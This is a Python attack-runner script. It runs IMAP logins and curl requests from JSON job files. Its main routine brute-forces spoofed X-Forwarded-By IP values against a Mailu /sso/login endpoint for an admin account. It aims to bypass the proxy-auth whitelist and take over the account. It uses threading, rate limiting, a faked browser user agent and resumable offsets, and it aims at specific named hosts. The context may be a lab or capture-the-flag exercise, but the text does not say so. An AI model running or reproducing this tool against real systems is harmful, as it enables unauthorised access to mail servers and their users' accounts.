import json,base64,subprocess,os,sys,time,socket,ssl,tempfile,re,threading,http.client,ipaddress,random
from collections import Counter

batch=os.environ.get("BATCH","default")
jf=os.environ.get("JOBS_FILE","jobs_%s.json"%batch)
if not os.path.exists(jf): jf="jobs.json"
raw=json.load(open(jf))
jobs=raw.get("jobs",raw) if isinstance(raw,dict) else raw

def conn(host,port,to,tls=False,sni=None):
    s=socket.create_connection((host,int(port)),timeout=to)
    if tls:
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s=ctx.wrap_socket(s,server_hostname=sni or host)
    return s

def rd_resp(s,to,maxb=65536):
    buf=b""; t0=time.time(); s.settimeout(max(0.3,to))
    while time.time()-t0<to and len(buf)<maxb:
        try: c=s.recv(8192)
        except Exception: break
        if not c: break
        buf+=c
        lines=buf.split(b"\n")
        if len(lines)>=2:
            last=lines[-2].rstrip(b"\r")
            if re.match(rb'^\d{3} ', last): break
    return buf

def do_imap(j):
    host=j["host"]; port=int(j.get("port",993)); to=float(j.get("timeout",10))
    out={"host":host,"port":port,"steps":[]}
    try:
        s=conn(host,port,to,tls=j.get("tls",True),sni=j.get("sni") or "imap.blob.team"); s.settimeout(to)
        def rresp(w):
            buf=b""; s.settimeout(w); t0=time.time()
            while time.time()-t0<w:
                try: c=s.recv(8192)
                except Exception: break
                if not c: break
                buf+=c
                if re.search(rb'\r?\n(OK|NO|BAD|BYE)\b', buf, re.I): break
            return buf
        g=rresp(5); out["greet"]=g[:300].decode("utf-8","replace")
        if j.get("user"):
            q=lambda v:'"'+v.replace('\\','\\\\').replace('"','\\"')+'"'
            s.sendall(("a1 LOGIN %s %s\r\n"%(q(j["user"]),q(j["password"]))).encode())
            r=rresp(to); out["login"]=r[:400].decode("utf-8","replace")
            out["ok"]=bool(re.search(rb'\r?\n?a1 OK', r, re.I))
            if out["ok"]:
                n=2
                for cmd in j.get("cmds",[]):
                    tag="a%d"%n; n+=1
                    s.sendall((tag+" "+cmd+"\r\n").encode()); rr=rresp(float(j.get("cmd_timeout",15)))
                    out["steps"].append({"tag":tag,"cmd":cmd[:200],"n":len(rr),"resp":rr[:6000].decode("utf-8","replace")})
        try:
            s.sendall(b"zz LOGOUT\r\n"); s.close()
        except Exception: pass
    except Exception as e:
        out["error"]=repr(e)[:200]
    return json.dumps(out,ensure_ascii=False).encode()

def do_http(j):
    url=j["url"]; method=j.get("method","GET").upper(); hdrs=j.get("headers") or {}
    timeout=int(j.get("timeout",20))
    base=tempfile.mktemp(prefix="h_",dir="/tmp"); hpath,bpath=base+".hdr",base+".body"
    cmd=["curl","-sS","-k","-m",str(timeout),"-X",method,"-D",hpath,"-o",bpath,"-w","%{http_code}|%{remote_ip}|%{time_total}"]
    if j.get("resolve"): cmd+=["--resolve",f"{j['resolve_host']}:{j.get('resolve_port',443)}:{j['resolve']}"]
    if j.get("http11"): cmd.insert(1,"--http1.1")
    if j.get("path_as_is"): cmd.insert(1,"--path-as-is")
    if j.get("follow",True): cmd.append("-L")
    if j.get("compressed",True): cmd.append("--compressed")
    for k,v in hdrs.items(): cmd+=["-H",f"{k}: {v}"]
    if j.get("body") is not None: cmd+=["--data-binary",j["body"]]
    cmd.append(url)
    try: p=subprocess.run(cmd,capture_output=True,timeout=timeout+15); out=p.stdout.decode('utf-8','replace').strip()
    except Exception as e: out='000|||'+repr(e)[:100]
    hdr=open(hpath,'rb').read(16000).decode('utf-8','replace') if os.path.exists(hpath) else ''
    body=open(bpath,'rb').read() if os.path.exists(bpath) else b''
    for f in (hpath,bpath):
        try: os.remove(f)
        except Exception: pass
    return json.dumps({"http_code":out,"hdr":hdr,"body_b64":base64.b64encode(body[:200000]).decode()},ensure_ascii=False).encode()

def do_httpjar(j):
    """sequence of HTTP steps sharing a cookie jar (curl -c/-b); returns each step's code/hdr/body."""
    timeout=int(j.get("timeout",20))
    base=tempfile.mktemp(prefix="j_",dir="/tmp"); jar=base+".jar"
    out={"steps":[],"jar":""}
    try:
        for st in j.get("steps",[]):
            url=st["url"]; method=st.get("method","GET").upper(); hdrs=st.get("headers") or {}
            hp,bp=base+".h",base+".b"
            cmd=["curl","-sS","-k","-m",str(timeout),"-X",method,"-c",jar,"-b",jar,"-D",hp,"-o",bp,"-w","%{http_code}|%{remote_ip}|%{time_total}"]
            if st.get("resolve"): cmd+=["--resolve",f"{st['resolve_host']}:{st.get('resolve_port',443)}:{st['resolve']}"]
            if st.get("follow"): cmd.append("-L")
            if st.get("compressed",True): cmd.append("--compressed")
            for k,v in hdrs.items(): cmd+=["-H",f"{k}: {v}"]
            if st.get("body") is not None: cmd+=["--data-binary",st["body"]]
            cmd.append(url)
            try: p=subprocess.run(cmd,capture_output=True,timeout=timeout+15); code=p.stdout.decode('utf-8','replace').strip()
            except Exception as e: code='000|||'+repr(e)[:100]
            hdr=open(hp,'rb').read(16000).decode('utf-8','replace') if os.path.exists(hp) else ''
            body=open(bp,'rb').read() if os.path.exists(bp) else b''
            for f in (hp,bp):
                try: os.remove(f)
                except Exception: pass
            out["steps"].append({"seq":st.get("seq"),"url":url,"http_code":code,"hdr":hdr,
                                 "body_len":len(body),"body_b64":base64.b64encode(body[:int(st.get("max_body",300000))]).decode()})
        try: out["jar"]=open(jar,'r',errors='replace').read()[:20000]
        except Exception: out["jar"]=""
    finally:
        try: os.remove(jar)
        except Exception: pass
    return json.dumps(out,ensure_ascii=False).encode()

class Limiter:
    def __init__(self, rate):
        self.interval = (1.0/rate) if rate and rate>0 else 0.0
        self.next = 0.0
        self.lock = threading.Lock()
    def wait(self, stop_evt, deadline):
        with self.lock:
            now = time.time()
            t = max(now, self.next)
            self.next = t + self.interval
        d = t - time.time()
        if d > 0: time.sleep(d)
        return not stop_evt.is_set() and time.time() < deadline

def do_sweep(j):
    """Grid-scan X-Forwarded-By values against Mailu /sso/login oracle.
    hit criterion: NOT (HTTP 500 and body contains 'is not on PROXY_AUTH_WHITELIST')."""
    host=j.get("host","m.blob.team"); port=int(j.get("port",443)); path=j.get("path","/sso/login")
    email=j.get("email","admin@m.blob.team"); hdr_name=j.get("hdr","X-Forwarded-By")
    threads=int(j.get("threads",24)); timeout=float(j.get("timeout",6))
    rate=float(j.get("rate",40)); max_seconds=float(j.get("max_seconds",720))
    stop_on_hit=bool(j.get("stop_on_hit",True)); connect_ip=j.get("connect_ip")

    # build ip list
    skip=set(j.get("skip") or [])
    ips=[]
    for cidr in j.get("cidrs",[]):
        net=ipaddress.ip_network(cidr,False)
        for ip in net.hosts() if net.prefixlen<31 else net:
            ips.append(str(ip))
    if j.get("ips"): ips.extend(j.get("ips"))
    if j.get("include_network"):  # include network/broadcast of /24 etc if asked
        for cidr in j.get("cidrs",[]):
            net=ipaddress.ip_network(cidr,False)
            for ip in net:
                s=str(ip)
                if s not in ips: ips.append(s)
    # dedupe preserving order, then skip, then shuffle, then slice
    _seen=set(); _u=[]
    for x in ips:
        if x not in _seen: _seen.add(x); _u.append(x)
    ips=_u
    if skip: ips=[x for x in ips if x not in skip]
    if j.get("shuffle_seed") is not None:
        rnd=random.Random(int(j["shuffle_seed"])); rnd.shuffle(ips)
    off=int(j.get("offset",0)); mh=int(j.get("max_hosts",0))
    ips=ips[off:]
    if mh>0: ips=ips[:mh]
    total=len(ips)
    t0=time.time(); deadline=t0+max_seconds
    stop=threading.Event(); lim=Limiter(rate)
    lk=threading.Lock(); idx=[0]
    counts=Counter(); errs=Counter(); hits=[]; anomalies=[]
    ua=j.get("ua","Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
    sslctx=ssl._create_unverified_context()
    keepalive=bool(j.get("keepalive",True)); rotate=int(j.get("rotate_every",25))

    def worker():
        c=None; nreq=0
        while not stop.is_set():
            with lk:
                if idx[0]>=total: return
                ip=ips[idx[0]]; idx[0]+=1
            if not lim.wait(stop, deadline): return
            st=None; body=b''; hdrs=[]; ok=False
            for attempt in (0,1):
                try:
                    if c is None or (keepalive and rotate>0 and nreq>=rotate):
                        if c is not None:
                            try: c.close()
                            except Exception: pass
                        c=http.client.HTTPSConnection(host,port,timeout=timeout,context=sslctx); nreq=0
                    h={hdr_name:ip,"X-Auth-Email":email,"User-Agent":ua,
                       "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                       "Accept-Language":"cs-CZ,cs;q=0.9,en;q=0.8"}
                    if not keepalive: h["Connection"]="close"
                    c.request("GET",path,headers=h)
                    r=c.getresponse(); body=r.read(4096); st=r.status
                    try: hdrs=r.getheaders()
                    except Exception: pass
                    nreq+=1
                    if not keepalive:
                        try: c.close()
                        except Exception: pass
                        c=None
                    ok=True; break
                except Exception as e:
                    if c is not None:
                        try: c.close()
                        except Exception: pass
                    c=None
                    if attempt==1:
                        with lk: errs[type(e).__name__]+=1
            if not ok: continue
            with lk:
                counts[str(st)]+=1
                if st==500 and b'is not on PROXY_AUTH_WHITELIST' in body:
                    pass
                elif (st==403 and (len(body)==548 or b'<center>nginx</center>' in body)) or st in (429,502,503,504) or st==0:
                    if len(anomalies)<300: anomalies.append([ip,st])
                else:
                    hits.append({"ip":ip,"st":st,"body":body[:400].decode('utf-8','replace'),
                                 "hdr":dict(hdrs) if hdrs else {}})
                    if stop_on_hit: stop.set(); return
    ts=[threading.Thread(target=worker,daemon=True) for _ in range(threads)]
    for t in ts: t.start()
    for t in ts: t.join(max(1,(deadline-time.time())+timeout+10))
    stop.set()
    el=time.time()-t0; tested=idx[0]
    out={"host":host,"path":path,"total":total,"tested":tested,"elapsed":round(el,1),
         "rps":round(tested/el,1) if el>0 else 0,"counts":dict(counts),"errs":dict(errs),
         "hits":hits,"anomalies":anomalies,"deadline_hit":time.time()>=deadline,
         "next_offset":off+tested if tested<total else None,"remaining":total-tested,
         "first_ip":ips[0] if ips else None,"last_tested":ips[tested-1] if tested>0 else None}
    return json.dumps(out,ensure_ascii=False).encode()

ip=''
try: ip=subprocess.run(["curl","-sS","-m","10","https://api.ipify.org"],capture_output=True).stdout.decode().strip()
except Exception: pass
res={"batch":batch,"runner_ip":ip,"ts":int(time.time()),"count":len(jobs),"results":[]}
for j in jobs:
    typ=j.get("type","http"); max_body=int(j.get("max_body",2000000))
    if j.get("sleep_before"):
        time.sleep(float(j["sleep_before"]))
    try:
        if typ=="imap": body=do_imap(j)
        elif typ=="sweep": body=do_sweep(j)
        elif typ=="httpjar": body=do_httpjar(j)
        else: body=do_http(j)
    except Exception as e:
        body=json.dumps({"error":repr(e)[:300]}).encode()
    if len(body)>max_body: body=body[:max_body]
    res["results"].append({"seq":j.get("seq"),"type":typ,"body_len":len(body),"body_b64":base64.b64encode(body).decode()})
open("results/"+batch+".json","w").write(json.dumps(res,ensure_ascii=False))
print("DONE",batch,len(jobs))
